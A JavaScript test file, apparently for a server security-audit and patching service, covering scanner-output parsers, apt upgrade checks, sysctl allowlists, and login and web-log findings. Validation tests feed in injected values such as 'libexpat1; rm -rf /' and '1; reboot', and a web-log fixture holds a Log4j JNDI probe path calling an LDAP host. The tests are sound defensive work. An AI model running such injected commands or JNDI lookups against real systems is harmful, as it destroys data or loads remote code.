import test from 'node:test'
import assert from 'node:assert/strict'
import fs from 'node:fs/promises'
import os from 'node:os'
import path from 'node:path'
import crypto from 'node:crypto'

import { computeNextRun, normalizeSchedule, profileSteps } from '../lib/schedule.js'
import {
  parseAptSimulation, analyzeUpgradeSimulation, validatePackageNames, validatePins, validateSysctlSettings,
  sameSourceBinaryPackages,
} from '../lib/remediation.js'
import { parseRkhunterWarnings, parseYaraOutput, loadYaraRules } from '../lib/malware.js'
import { parseLynisReport } from '../lib/lynis.js'
import { parseDebsecanDetail, compareDpkgVersions, extractSeverity, compareMavenVersions, pickFixedVersion } from '../lib/vuln.js'
import { SmartAuditService } from '../lib/index.js'
import { defaultSchedule } from '../lib/schedule.js'
import { buildLoginFindings, isPublicIp } from '../lib/login.js'
import { buildWebFindings } from '../lib/weblogs.js'
import { evaluateSysctlConfig } from '../lib/config.js'
import { resolveModules, normalizeModules } from '../lib/modules.js'
import { sortFindings, applyAcknowledgements, summarizeFindings } from '../lib/findings.js'

test('scheduler computes local-clock occurrences and ignores time for hourly slots', () => {
  const hourly = new Date(computeNextRun({ enabled: true, frequency: 'hourly', time: '03:30' }, new Date('2026-12-22T10:15:00+08:00')))
  assert.equal(hourly.getMinutes(), 0)
  assert.equal(hourly.getSeconds(), 0)

  const six = new Date(computeNextRun({ enabled: true, frequency: 'every6h', time: '03:30' }, new Date('2026-12-22T10:15:00+08:00')))
  assert.equal(six.getHours(), 12)
  assert.equal(six.getMinutes(), 0)

  const weekly = new Date(computeNextRun({ enabled: true, frequency: 'weekly', weekday: 1, time: '03:30' }, new Date('2026-12-22T10:15:00+08:00')))
  assert.equal(weekly.getDay(), 1)
  assert.equal(weekly.getHours(), 3)
  assert.equal(weekly.getMinutes(), 30)
  assert.ok(weekly.getTime() > new Date('2026-12-22T10:15:00+08:00').getTime())

  assert.equal(computeNextRun({ enabled: false, frequency: 'daily', time: '03:30' }), null)
  assert.equal(normalizeSchedule({ enabled: true, frequency: 'quick', profile: 'quick' }).profile, 'standard')
})

test('Lynis, rkhunter and YARA parsers keep only relevant evidence', async () => {
  const lynis = parseLynisReport([
    'hardening_index=64',
    'tests_executed=KRNL-6000|AUTH-9229|SSH-7408',
    'warning[]=PKGS-7392|Vulnerable packages found.|-|-|',
    'suggestion[]=BOOT-5122|Set a GRUB password.|-|-|',
  ].join('\n'))
  assert.equal(lynis.hardeningIndex, 64)
  assert.equal(lynis.testsExecuted, 3)
  assert.equal(lynis.warnings.length, 1)
  assert.equal(lynis.suggestions.length, 1)

  const rk = parseRkhunterWarnings(
    'Warning: no copy of the group file exists.\nWarning: no copy of the passwd file exists.\nWarning: Suspicious file /tmp/evil found\n  traced from /tmp/start',
  )
  assert.equal(rk.length, 1)
  assert.match(rk[0], /Suspicious file/)
  assert.match(rk[0], /traced from/)

  const yara = parseYaraOutput('Webshell_Example /srv/web/a.php\n#SMART_AUDIT_FILES=10\n')
  assert.deepEqual(yara, [{ rule: 'Webshell_Example', file: '/srv/web/a.php' }])
  const rules = await loadYaraRules()
  assert.ok(rules.ruleCount > 500)
  assert.equal(rules.hash.length, 64)
})

test('apt simulation accepts only in-place upgrades of the requested packages', () => {
  const ok = parseAptSimulation([
    'Inst libexpat1 [2.5.0-1+deb12u5] (2.5.0-1+deb12u6 Debian-Security:12/stable-security [amd64])',
    'Conf libexpat1 (2.5.0-1+deb12u6 Debian-Security:12/stable-security [amd64])',
  ].join('\n'))
  assert.equal(ok.installs.length, 1)
  assert.equal(ok.removals.length, 0)
  assert.equal(analyzeUpgradeSimulation(ok, ['libexpat1']).supported, true)

  const extra = parseAptSimulation([
    'Inst libexpat1 [1] (2 [amd64])',
    'Inst libnew (2 [amd64])',
    'Remv libold [1]',
  ].join('\n'))
  const analyzed = analyzeUpgradeSimulation(extra, ['libexpat1'])
  assert.equal(analyzed.supported, false)
  assert.ok(analyzed.reasons.some((r) => r.includes('卸载')))
  assert.ok(analyzed.reasons.some((r) => r.includes('新增安装')))

  assert.throws(() => validatePackageNames(['libexpat1; rm -rf /']))
  assert.throws(() => validatePins(['libexpat1']))
})

test('same-source sibling binaries are allowed to upgrade together with the finding package', () => {
  const factsPackages = [
    { name: 'krb5-locales', source: 'krb5', version: '1.20.1-6ubuntu2.6' },
    { name: 'libgssapi-krb5-2', source: 'krb5', version: '1.20.1-6ubuntu2.8' },
    { name: 'libk5crypto3', source: 'krb5', version: '1.20.1-6ubuntu2.8' },
    { name: 'libkrb5-3', source: 'krb5', version: '1.20.1-6ubuntu2.8' },
    { name: 'libkrb5support0', source: 'krb5', version: '1.20.1-6ubuntu2.8' },
    { name: 'curl', source: 'curl', version: '8.5.0' },
  ]
  const siblings = sameSourceBinaryPackages(factsPackages, ['krb5', 'krb5'])
  assert.deepEqual(siblings.sort(), ['krb5-locales', 'libgssapi-krb5-2', 'libk5crypto3', 'libkrb5-3', 'libkrb5support0'])
  assert.deepEqual(sameSourceBinaryPackages(factsPackages, []), [])
  assert.deepEqual(sameSourceBinaryPackages(factsPackages, [undefined, null]), [])
  assert.deepEqual(sameSourceBinaryPackages(null, ['krb5']), [])

  // The 27-CVE krb5 case: apt upgrading krb5-locales also upgrades its siblings.
  const sim = parseAptSimulation([
    'Inst krb5-locales [1.20.1-6ubuntu2.6] (1.20.1-6ubuntu2.12 Ubuntu-Security:24.04/noble-security [all])',
    'Inst libgssapi-krb5-2 [1.20.1-6ubuntu2.8] (1.20.1-6ubuntu2.12 Ubuntu-Security:24.04/noble-security [amd64])',
    'Inst libk5crypto3 [1.20.1-6ubuntu2.8] (1.20.1-6ubuntu2.12 Ubuntu-Security:24.04/noble-security [amd64])',
    'Inst libkrb5-3 [1.20.1-6ubuntu2.8] (1.20.1-6ubuntu2.12 Ubuntu-Security:24.04/noble-security [amd64])',
    'Inst libkrb5support0 [1.20.1-6ubuntu2.8] (1.20.1-6ubuntu2.12 Ubuntu-Security:24.04/noble-security [amd64])',
  ].join('\n'))
  const narrow = analyzeUpgradeSimulation(sim, ['krb5-locales'])
  assert.equal(narrow.supported, true, 'in-place sibling upgrades are allowed')
  assert.equal(narrow.changes.length, 5)
  assert.deepEqual(narrow.dependencies.map((c) => c.name).sort(), ['libgssapi-krb5-2', 'libk5crypto3', 'libkrb5-3', 'libkrb5support0'])
  const expanded = [...new Set(['krb5-locales', ...siblings])]
  const analyzed = analyzeUpgradeSimulation(sim, expanded)
  assert.equal(analyzed.supported, true)
  assert.equal(analyzed.changes.length, 5)
  assert.equal(analyzed.dependencies.length, 0)
  assert.ok(analyzed.changes.some((c) => c.name === 'libkrb5-3' && c.from === '1.20.1-6ubuntu2.8' && c.to === '1.20.1-6ubuntu2.12'))

  // Dependency upgrades are allowed and reported (python3.12 pulling libexpat1).
  const pySim = parseAptSimulation([
    'Inst python3.12 [3.12.3-1ubuntu0.17] (3.12.3-1ubuntu0.18 Ubuntu-Security:24.04/noble-security [amd64])',
    'Inst libexpat1 [2.6.1-2ubuntu0.6] (2.6.1-2ubuntu0.7 Ubuntu-Security:24.04/noble-security [amd64])',
    'Inst libexpat1-dev [2.6.1-2ubuntu0.6] (2.6.1-2ubuntu0.7 Ubuntu-Security:24.04/noble-security [amd64])',
  ].join('\n'))
  const pyAnalyzed = analyzeUpgradeSimulation(pySim, ['python3.12'])
  assert.equal(pyAnalyzed.supported, true)
  assert.equal(pyAnalyzed.changes.length, 3)
  assert.deepEqual(pyAnalyzed.dependencies.map((c) => c.name), ['libexpat1', 'libexpat1-dev'])

  // New installs and removals are still rejected: those change the machine shape.
  const unrelated = parseAptSimulation([
    'Inst krb5-locales [1.20.1-6ubuntu2.6] (1.20.1-6ubuntu2.12 Ubuntu-Security:24.04/noble-security [all])',
    'Inst someunrelated (2 [amd64])',
    'Remv someold [1]',
  ].join('\n'))
  const rejected = analyzeUpgradeSimulation(unrelated, expanded)
  assert.equal(rejected.supported, false)
  assert.ok(rejected.reasons.some((r) => r.includes('新增安装') && r.includes('someunrelated')))
  assert.ok(rejected.reasons.some((r) => r.includes('卸载') && r.includes('someold')))
})

test('Debian version comparison and debsecan detail prefer the branch fix', () => {
  assert.ok(compareDpkgVersions('2.5.0-1+deb12u6', '2.5.0-1+deb12u5') > 0)
  assert.ok(compareDpkgVersions('1:9.2p1-2+deb12u10', '1:9.2p1-2+deb12u9') > 0)
  const blocks = parseDebsecanDetail([
    'CVE-2026-113351 (fixed)',
    '  libexpat denial of service',
    '  installed: libexpat1 2.5.0-1+deb12u5',
    '             (built from expat 2.5.0-1+deb12u5)',
    '  fixed in unstable: expat 2.10.0-1 (source package)',
    '  fixed on branch:   expat 2.5.0-1+deb12u6 (source package)',
    '  fixed on branch:   expat 2.7.9-1+deb13u1 (source package)',
    '  fix is available for the selected suite (bookworm)',
  ].join('\n'))
  assert.equal(blocks.length, 1)
  assert.equal(blocks[0].fixedVersion, '2.5.0-1+deb12u6')
  assert.equal(blocks[0].fixedSource, 'expat')
  assert.equal(extractSeverity({ severity: [{ type: 'CVSS_V3', score: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H' }] }).severity, 'critical')
})

test('service restart recovers stuck verification plans and recheck enqueues a scan', async () => {
  const tmp = await fs.mkdtemp(path.join(os.tmpdir(), 'sc-test-'))
  try {
    const svc = new SmartAuditService({ dataDir: tmp, seedAliases: [] })
    await svc.init()
    svc.state.seeded = true
    svc.state.nodes.node_x = {
      id: 'node_x', alias: 'node-a', hostname: 'x', user: 'root', port: 22,
      enabled: true, source: 'user', enrolledAt: new Date().toISOString(),
      schedule: { ...defaultSchedule(), nextRunAt: null }, snapshot: null, lastScanAt: null, lastPrepare: null,
    }
    const base = {
      nodeId: 'node_x', nodeAlias: 'node-a', findingId: 'f_x', engine: 'debsecan',
      title: 'x', changes: [{ name: 'libexpat1', from: 'a', to: 'b' }],
      createdAt: new Date().toISOString(), approvedAt: null, finishedAt: null,
      error: null, outputTail: null, backupPath: null, verificationNote: null, verifiedAt: null,
      unsupportedReason: null, commandPreview: '', impact: null, rollback: '',
    }
    for (let i = 0; i < 35; i += 1) {
      svc.state.plans.push({ ...base, id: 'pl_' + String(i).padStart(12, '0'), status: 'planned', findingId: 'f_' + i })
    }
    svc.state.plans.push({ ...base, id: 'pl_aaaaaaaaaaaa', status: 'applied', findingId: 'f_applied', verificationJobId: 'job_x' })
    await svc.store.flush()
    svc.dispose()

    const svc2 = new SmartAuditService({ dataDir: tmp, seedAliases: [] })
    await svc2.init()
    const applied = svc2.state.plans.find((p) => p.id === 'pl_aaaaaaaaaaaa')
    assert.equal(applied.status, 'verification_failed')
    const boot = await svc2.handle({ action: 'bootstrap' })
    assert.equal(boot.overview.plans.length, 36)
    assert.equal(boot.overview.controlPlane.localScannerInstalled, false)
    svc2._drain = () => {}
    await svc2.handle({ action: 'remediation.recheck', planId: 'pl_aaaaaaaaaaaa' })
    assert.equal(applied.status, 'applied')
    assert.equal(svc2.state.jobs[0].trigger, 'verification')
    assert.equal(svc2.state.jobs[0].profile, 'standard')
    svc2.dispose()
    await svc2.store.waitForWrites()
  } finally {
    await fs.rm(tmp, { recursive: true, force: true })
  }
})

test('plugin upgrade queues a one-time standard refresh for legacy snapshots', async () => {
  const tmp = await fs.mkdtemp(path.join(os.tmpdir(), 'sc-test-refresh-'))
  try {
    const svc = new SmartAuditService({ dataDir: tmp, seedAliases: [] })
    await svc.init()
    svc.state.seeded = true
    svc.state.meta.snapshotSchema = 1
    svc.state.nodes.node_old = {
      id: 'node_old', alias: 'node-a', hostname: 'x', user: 'root', port: 22,
      enabled: true, source: 'user', enrolledAt: new Date().toISOString(),
      schedule: { ...defaultSchedule(), enabled: false, nextRunAt: null },
      snapshot: { collectedAt: new Date().toISOString(), findings: [], engines: {} },
      lastScanAt: null, lastPrepare: null,
    }
    await svc.store.flush()
    svc.dispose()
    await svc.store.waitForWrites()

    const svc2 = new SmartAuditService({ dataDir: tmp, seedAliases: [] })
    await svc2.init()
    assert.equal(svc2.state.meta.snapshotSchema, 4)
    assert.equal(svc2.state.jobs[0].nodeId, 'node_old')
    assert.equal(svc2.state.jobs[0].trigger, 'manual')
    assert.equal(svc2.state.jobs[0].profile, 'standard')
    assert.equal(svc2.state.jobs[0].status, 'queued')
    svc2._drain = () => {}
    svc2.dispose()
    await svc2.store.waitForWrites()

    const svc3 = new SmartAuditService({ dataDir: tmp, seedAliases: [] })
    await svc3.init()
    assert.equal(svc3.state.jobs.filter((j) => j.status === 'queued').length, 0)
    svc3.dispose()
    await svc3.store.waitForWrites()
  } finally {
    await fs.rm(tmp, { recursive: true, force: true })
  }
})

test('login findings detect brute force, success after failures and new countries', () => {
  const activity = {
    windowDays: 7, totalFailed: 280, totalAccepted: 3,
    failedByIp: [
      { ip: '203.0.113.10', count: 250, users: ['root'], invalidUsers: ['admin'], firstAt: '2026-12-20T00:00:00Z', lastAt: '2026-12-22T00:00:00Z', geo: { country: 'Netherlands', countryCode: 'NL', city: 'Amsterdam' } },
      { ip: '203.0.113.20', count: 30, users: ['root'], invalidUsers: [], firstAt: '2026-12-20T00:00:00Z', lastAt: '2026-12-21T00:00:00Z', geo: { country: 'Germany', countryCode: 'DE', city: 'Frankfurt' } },
    ],
    acceptedByIp: [
      { ip: '203.0.113.20', count: 2, users: ['ubuntu'], methods: ['publickey'], firstAt: '2026-12-21T01:00:00Z', lastAt: '2026-12-21T02:00:00Z', geo: { country: 'Germany', countryCode: 'DE', city: 'Frankfurt' } },
    ],
  }
  const baseline = buildLoginFindings(activity, null)
  assert.equal(baseline.findings.filter((f) => f.loginKind === 'new_country').length, 0)
  assert.deepEqual(baseline.knownCountries, ['DE'])
  const highBrute = baseline.findings.find((f) => f.loginKind === 'brute_force' && f.sourceIp === '203.0.113.10')
  const mediumBrute = baseline.findings.find((f) => f.loginKind === 'brute_force' && f.sourceIp === '203.0.113.20')
  const successAfter = baseline.findings.find((f) => f.loginKind === 'success_after_failures')
  assert.equal(highBrute.severity, 'high')
  assert.equal(mediumBrute.severity, 'medium')
  assert.equal(successAfter.severity, 'critical')
  assert.match(highBrute.detail, /250/)
  assert.match(successAfter.detail, /30 次 SSH 登录失败/)

  const changed = buildLoginFindings(activity, { knownCountries: ['US'] })
  const newCountry = changed.findings.find((f) => f.loginKind === 'new_country')
  assert.ok(newCountry)
  assert.equal(newCountry.severity, 'medium')
  assert.deepEqual(changed.knownCountries, ['DE', 'US'])
  assert.equal(isPublicIp('1.1.1.1'), true)
  assert.equal(isPublicIp('203.0.113.20'), false)
  for (const privateIp of ['10.0.0.1', '127.0.0.1', '192.168.1.1', '::1', 'fe80::1', '100.64.1.2']) {
    assert.equal(isPublicIp(privateIp), false, privateIp)
  }
})

test('sysctl hardening controls and validation stay on the safe allowlist', () => {
  const findings = evaluateSysctlConfig({
    'kernel.kptr_restrict': '0',
    'net.ipv4.conf.all.send_redirects': '1',
    'kernel.randomize_va_space': '2',
  })
  assert.equal(findings.length, 2)
  assert.ok(findings.every((f) => f.remediation?.kind === 'sysctl' && f.engine === 'config'))
  assert.equal(evaluateSysctlConfig({ 'kernel.kptr_restrict': '1', 'net.ipv4.conf.all.send_redirects': '0' }).length, 0)
  assert.equal(validateSysctlSettings([{ key: 'kernel.kptr_restrict', current: '0', desired: '1' }]).length, 1)
  assert.throws(() => validateSysctlSettings([{ key: 'net.ipv4.ip_forward', current: '0', desired: '1' }]), /允许列表/)
  assert.throws(() => validateSysctlSettings([{ key: 'kernel.kptr_restrict', current: '0', desired: '1; reboot' }]), /格式无效/)
})

test('KEV findings sort ahead of severity and the login step is in standard/full', () => {
  const sorted = sortFindings([
    { title: 'high', severity: 'high', category: 'vulnerability', epss: { score: 0.9 } },
    { title: 'kev-medium', severity: 'medium', category: 'vulnerability', kev: { dateAdded: '2026-12-01' }, epss: { score: 0.01 } },
    { title: 'high-low-epss', severity: 'high', category: 'vulnerability', epss: { score: 0.001 } },
  ])
  assert.equal(sorted[0].title, 'kev-medium')
  assert.equal(sorted[1].title, 'high')
  assert.ok(profileSteps('standard').includes('login'))
  assert.ok(profileSteps('full').includes('login'))
  assert.ok(!profileSteps('quick').includes('login'))
  assert.ok(profileSteps('standard').includes('web'))
  assert.ok(profileSteps('full').includes('web'))
})

test('acknowledged findings are excluded from open summaries and can be restored', () => {
  const findings = [
    { fingerprint: 'fp_a', severity: 'high', category: 'vulnerability', engine: 'osv', isNew: true, remediation: { kind: 'apt' } },
    { fingerprint: 'fp_b', severity: 'medium', category: 'login', engine: 'login', isNew: false },
  ]
  const acks = [{ id: 'ack_1', nodeId: 'n1', fingerprint: 'fp_a', createdAt: '2026-12-23T00:00:00Z', note: 'reviewed' }]
  const applied = applyAcknowledgements(findings, acks, 'n1')
  assert.equal(applied[0].acknowledged, true)
  assert.equal(applied[0].ackId, 'ack_1')
  assert.equal(applied[0].ackNote, 'reviewed')
  assert.equal(applied[0].isNew, false)
  assert.equal(applied[1].acknowledged, false)
  const summary = summarizeFindings(applied)
  assert.equal(summary.high, 0)
  assert.equal(summary.actionable, 0)
  assert.equal(summary.total, 1)
  assert.equal(summary.totalAll, 2)
  assert.equal(summary.acknowledgedCount, 1)
  const restored = applyAcknowledgements(applied, [], 'n1')
  assert.equal(restored[0].acknowledged, false)
  assert.equal(restored[0].ackId, null)
  assert.equal(restored[0].ackNote, '')
  assert.equal(restored[0].isNew, false)
  const otherNode = applyAcknowledgements(findings, acks, 'n2')
  assert.equal(otherNode[0].acknowledged, false)
})

test('acknowledge persists through reload and unacknowledge restores open counts', async () => {
  const tmp = await fs.mkdtemp(path.join(os.tmpdir(), 'sc-test-ack-'))
  try {
    const makeFinding = (id, fingerprint, severity) => ({
      id, fingerprint, severity, category: 'vulnerability', engine: 'osv',
      title: `Risk ${id}`, isNew: true, remediation: { kind: 'apt' }, links: [],
    })
    const svc = new SmartAuditService({ dataDir: tmp, seedAliases: [] })
    await svc.init()
    svc.overview = async () => ({ nodes: [], plans: [], jobs: [], batches: [], totals: {} })
    svc.state.seeded = true
    const initial = [makeFinding('f_ack1', 'fp_ack1', 'high'), makeFinding('f_ack2', 'fp_ack2', 'medium')]
    svc.state.nodes.node_ack = {
      id: 'node_ack', alias: 'node-a', hostname: 'x', user: 'root', port: 22,
      enabled: true, source: 'user', enrolledAt: new Date().toISOString(),
      schedule: { ...defaultSchedule(), enabled: false, nextRunAt: null },
      snapshot: { collectedAt: new Date().toISOString(), findings: initial, summary: summarizeFindings(initial) },
      lastScanAt: null, lastPrepare: null,
    }
    await svc.store.flush()
    const ack = await svc._acknowledgeFinding('f_ack1', 'accepted by ops')
    assert.ok(ack.ackId)
    assert.equal(svc.state.acknowledgements.length, 1)
    const node = svc.state.nodes.node_ack
    assert.equal(node.snapshot.findings.find((f) => f.id === 'f_ack1').acknowledged, true)
    assert.equal(node.snapshot.summary.high, 0)
    assert.equal(node.snapshot.summary.acknowledgedCount, 1)
    assert.equal(node.snapshot.summary.medium, 1)
    svc.dispose()
    await svc.store.waitForWrites()

    const svc2 = new SmartAuditService({ dataDir: tmp, seedAliases: [] })
    await svc2.init()
    svc2.overview = async () => ({ nodes: [], plans: [], jobs: [], batches: [], totals: {} })
    const persisted = svc2.state.nodes.node_ack.snapshot.findings
    assert.equal(persisted.find((f) => f.id === 'f_ack1').acknowledged, true)
    assert.equal(persisted.find((f) => f.id === 'f_ack1').ackNote, 'accepted by ops')
    await svc2._unacknowledgeFinding('f_ack1')
    assert.equal(svc2.state.acknowledgements.length, 0)
    assert.equal(svc2.state.nodes.node_ack.snapshot.summary.high, 1)
    assert.equal(svc2.state.nodes.node_ack.snapshot.summary.acknowledgedCount, 0)
    svc2.dispose()
    await svc2.store.waitForWrites()
  } finally {
    await fs.rm(tmp, { recursive: true, force: true })
  }
})

test('bulk acknowledge and unacknowledge update multiple findings atomically', async () => {
  const tmp = await fs.mkdtemp(path.join(os.tmpdir(), 'sc-test-ack-bulk-'))
  try {
    const svc = new SmartAuditService({ dataDir: tmp, seedAliases: [] })
    await svc.init()
    svc.overview = async () => ({ nodes: [], plans: [], jobs: [], batches: [], totals: {} })
    svc.state.seeded = true
    const findings = ['f_bulk1', 'f_bulk2', 'f_bulk3'].map((id, index) => ({
      id, fingerprint: `fp_${id}`, severity: index === 0 ? 'high' : 'medium',
      category: 'login', engine: 'login', title: `Risk ${id}`, isNew: true,
      remediation: { kind: 'manual', reason: 'manual' }, links: [],
    }))
    svc.state.nodes.node_bulk = {
      id: 'node_bulk', alias: 'node-a', hostname: 'x', user: 'root', port: 22,
      enabled: true, source: 'user', enrolledAt: new Date().toISOString(),
      schedule: { ...defaultSchedule(), enabled: false, nextRunAt: null },
      snapshot: { collectedAt: new Date().toISOString(), findings, summary: summarizeFindings(findings) },
      lastScanAt: null, lastPrepare: null,
    }
    const res = await svc._acknowledgeFindingsBatch(['f_bulk1', 'f_bulk2', 'f_bulk1'], 'bulk note')
    assert.equal(res.added, 2)
    assert.equal(svc.state.acknowledgements.length, 2)
    assert.equal(svc.state.acknowledgements[0].note, 'bulk note')
    const node = svc.state.nodes.node_bulk
    assert.equal(node.snapshot.summary.acknowledgedCount, 2)
    assert.equal(node.snapshot.summary.high, 0)
    assert.equal(node.snapshot.summary.medium, 1)
    assert.equal(node.snapshot.summary.total, 1)
    assert.equal(node.snapshot.findings.find((f) => f.id === 'f_bulk3').acknowledged, false)
    const again = await svc._acknowledgeFindingsBatch(['f_bulk1', 'f_bulk2'])
    assert.equal(again.added, 0)
    assert.equal(again.existing, 2)
    await assert.rejects(() => svc._acknowledgeFindingsBatch(['f_bulk1', 'f_missing']), /已被新一次巡检替换/)
    assert.equal(svc.state.acknowledgements.length, 2, 'a failed validation must not partially acknowledge')
    const undo = await svc._unacknowledgeFindingsBatch(['f_bulk1', 'f_bulk2'])
    assert.equal(undo.removed, 2)
    assert.equal(svc.state.acknowledgements.length, 0)
    assert.equal(node.snapshot.summary.acknowledgedCount, 0)
    assert.equal(node.snapshot.summary.total, 3)
    assert.equal(node.snapshot.summary.high, 1)
    svc.dispose()
    await svc.store.waitForWrites()
  } finally {
    await fs.rm(tmp, { recursive: true, force: true })
  }
})

test('batch repair runs plans in order, stops on failure and resumes remaining items', async () => {
  const tmp = await fs.mkdtemp(path.join(os.tmpdir(), 'sc-test-batch-'))
  const waitFor = async (check) => {
    const started = Date.now()
    while (!check()) {
      if (Date.now() - started > 5000) throw new Error('batch test timed out')
      await new Promise((resolve) => setTimeout(resolve, 15))
    }
  }
  try {
    const svc = new SmartAuditService({ dataDir: tmp, seedAliases: [] })
    await svc.init()
    svc.overview = async () => ({ nodes: [], plans: [], jobs: [], batches: [], totals: {} })
    svc.state.seeded = true
    const now = new Date().toISOString()
    svc.state.plans = ['pl_1', 'pl_2', 'pl_3'].map((id, i) => ({
      id, kind: 'apt', nodeId: 'node_b', nodeAlias: 'node-a', title: `Plan ${i + 1}`,
      status: 'planned', approvedAt: null, startedAt: null, finishedAt: null,
      expiresAt: new Date(Date.now() + 3600 * 1000).toISOString(), createdAt: now,
    }))
    svc.state.batches = [{
      id: 'bt_test', status: 'planned', createdAt: now, approvedAt: null, startedAt: null,
      finishedAt: null, currentItemId: null, error: null,
      items: svc.state.plans.map((plan, i) => ({
        id: `bi_${i + 1}`, planId: plan.id, nodeId: 'node_b', nodeAlias: 'node-a',
        title: plan.title, findingId: `f_${i + 1}`, status: 'pending', error: null,
        startedAt: null, finishedAt: null, verificationJobId: null,
      })),
    }]
    await svc.store.flush()
    const order = []
    let failSecond = true
    svc._approvePlan = async (planId, context) => {
      assert.equal(context.batchId, 'bt_test')
      order.push(planId)
      const plan = svc.state.plans.find((p) => p.id === planId)
      if (planId === 'pl_2' && failSecond) {
        plan.status = 'failed'
        plan.error = 'mock apply failure'
      } else {
        plan.status = 'verified'
        plan.verifiedAt = new Date().toISOString()
      }
      return { notice: 'mock' }
    }
    await svc._approveBatch('bt_test')
    await waitFor(() => svc.state.batches[0].status !== 'running' && !svc.batchRunner)
    assert.deepEqual(order, ['pl_1', 'pl_2'])
    assert.equal(svc.state.batches[0].status, 'partial')
    assert.deepEqual(svc.state.batches[0].items.map((item) => item.status), ['verified', 'failed', 'pending'])
    assert.match(svc.state.batches[0].error, /Plan 2/)

    let resumedOrder = []
    svc._approvePlan = async (planId, context) => {
      assert.equal(context.batchId, 'bt_test')
      resumedOrder.push(planId)
      const plan = svc.state.plans.find((p) => p.id === planId)
      plan.status = 'verified'
      plan.verifiedAt = new Date().toISOString()
      return { notice: 'mock' }
    }
    await svc._resumeBatch('bt_test')
    await waitFor(() => svc.state.batches[0].status !== 'running' && !svc.batchRunner)
    assert.deepEqual(resumedOrder, ['pl_3'])
    assert.equal(svc.state.batches[0].status, 'partial')
    assert.deepEqual(svc.state.batches[0].items.map((item) => item.status), ['verified', 'failed', 'verified'])
    svc.dispose()
    await svc.store.waitForWrites()
  } finally {
    await fs.rm(tmp, { recursive: true, force: true })
  }
})

test('batch planning preserves selection order and merges same source/system groups', async () => {
  const tmp = await fs.mkdtemp(path.join(os.tmpdir(), 'sc-test-batch-plan-'))
  try {
    const svc = new SmartAuditService({ dataDir: tmp, seedAliases: [] })
    await svc.init()
    svc.overview = async () => ({ nodes: [], plans: [], jobs: [], batches: [], totals: {} })
    svc.state.seeded = true
    const finding = (id, kind, sourcePackage, engine = 'osv') => ({
      id, fingerprint: `fp_${id}`, title: `Risk ${id}`, severity: 'medium',
      category: kind === 'sysctl' ? 'configuration' : 'vulnerability', engine: kind === 'sysctl' ? 'config' : engine,
      nodeEnabled: true, isNew: true,
      remediation: kind === 'sysctl'
        ? { kind, setting: 'kernel.kptr_restrict', current: '0', desired: '1' }
        : { kind, sourcePackage, binaryPackages: ['pkg'] },
    })
    const findings = [
      finding('f_a1', 'apt', 'alpha'), finding('f_b', 'apt', 'beta'),
      finding('f_a2', 'apt', 'alpha'), finding('f_c1', 'sysctl'),
      finding('f_c2', 'sysctl'), finding('f_manual', 'manual'),
    ]
    svc.state.nodes.node_batch = {
      id: 'node_batch', alias: 'node-a', hostname: 'x', user: 'root', port: 22,
      enabled: true, source: 'user', enrolledAt: new Date().toISOString(),
      schedule: { ...defaultSchedule(), enabled: false, nextRunAt: null },
      snapshot: { collectedAt: new Date().toISOString(), findings, summary: summarizeFindings(findings) },
      lastScanAt: null, lastPrepare: null,
    }
    const called = []
    svc._planRemediation = async (findingId) => {
      called.push(findingId)
      const planId = `pl_batchtest_${called.length}`
      svc.state.plans.unshift({
        id: planId, kind: 'apt', nodeId: 'node_batch', nodeAlias: 'node-a',
        title: `Plan ${findingId}`, status: 'planned', expiresAt: new Date(Date.now() + 3600_000).toISOString(),
        createdAt: new Date().toISOString(), findingId,
      })
      return { planId }
    }
    const res = await svc._planBatch(['f_a1', 'f_b', 'f_a2', 'f_c1', 'f_c2'])
    assert.ok(res.batchId)
    assert.deepEqual(called, ['f_a1', 'f_b', 'f_c1'])
    assert.equal(svc.state.batches[0].items.length, 3)
    assert.deepEqual(svc.state.batches[0].items.map((item) => item.findingId), ['f_a1', 'f_b', 'f_c1'])
    assert.equal(svc.state.batches[0].status, 'planned')
    await assert.rejects(() => svc._planBatch(['f_manual']), /不支持批量自动修复/)
    await assert.rejects(() => svc._planBatch(['f_a1', 'f_unknown']), /已被新一次巡检替换/)
    svc.dispose()
    await svc.store.waitForWrites()
  } finally {
    await fs.rm(tmp, { recursive: true, force: true })
  }
})

test('Maven version comparison and fixed-version selection pick the next fixed release', () => {
  assert.ok(compareMavenVersions('2.15.0', '2.14.1') > 0)
  assert.ok(compareMavenVersions('5.3.20', '5.3.18') > 0)
  assert.ok(compareMavenVersions('2.0.0-RC1', '2.0.0') < 0)
  assert.ok(compareMavenVersions('4.1.100.Final', '4.1.99.Final') > 0)
  const vuln = {
    affected: [{
      package: { ecosystem: 'Maven', name: 'org.apache.logging.log4j:log4j-core' },
      ranges: [{
        type: 'ECOSYSTEM',
        events: [{ introduced: '2.0-beta9' }, { fixed: '2.15.0' }, { fixed: '2.16.0' }, { fixed: '2.17.1' }],
      }],
    }],
  }
  const opts = { packageName: 'org.apache.logging.log4j:log4j-core' }
  assert.equal(pickFixedVersion(vuln, 'Maven', '2.14.1', opts).fixedVersion, '2.15.0')
  assert.equal(pickFixedVersion(vuln, 'Maven', '2.16.0', opts).fixedVersion, '2.17.1')
  assert.equal(pickFixedVersion(vuln, 'Maven', '2.17.1', opts).fixedVersion, null)
})

test('web log findings aggregate exploit probes and auth brute force', () => {
  const activity = {
    windowDays: 7,
    patterns: {
      log4j_jndi: {
        count: 3,
        topIps: [{ ip: '203.0.113.10', count: 2, geo: { country: 'Netherlands', city: 'Amsterdam' } }],
        paths: ['/$%7Bjndi:ldap://example.invalid/a%7D'],
        firstAt: '2026-12-20T00:00:00Z', lastAt: '2026-12-22T01:00:00Z',
      },
      sensitive_java_endpoint: {
        count: 5, topIps: [{ ip: '203.0.113.11', count: 5, geo: null }],
        paths: ['/actuator/env'], firstAt: '2026-12-21T00:00:00Z', lastAt: '2026-12-21T01:00:00Z',
      },
    },
    authFailures: {
      total: 32,
      byIp: [{
        ip: '203.0.113.20', failCount: 30, successCount: 2,
        firstFailAt: '2026-12-22T00:00:00Z', lastFailAt: '2026-12-22T00:10:00Z',
        firstSuccessAt: '2026-12-22T00:11:00Z', lastSuccessAt: '2026-12-22T00:12:00Z',
        firstFailAt: '2026-12-22T00:00:00Z', lastFailAt: '2026-12-22T00:10:00Z',
        paths: ['/api/mobile/v1/auth/login'], successPaths: ['/api/mobile/v1/auth/login'],
        geo: { country: 'Germany', city: 'Frankfurt' },
      }],
    },
  }
  const findings = buildWebFindings(activity)
  const byFp = Object.fromEntries(findings.map((f) => [f.fingerprint, f]))
  const log4j = byFp['web|pattern|log4j_jndi']
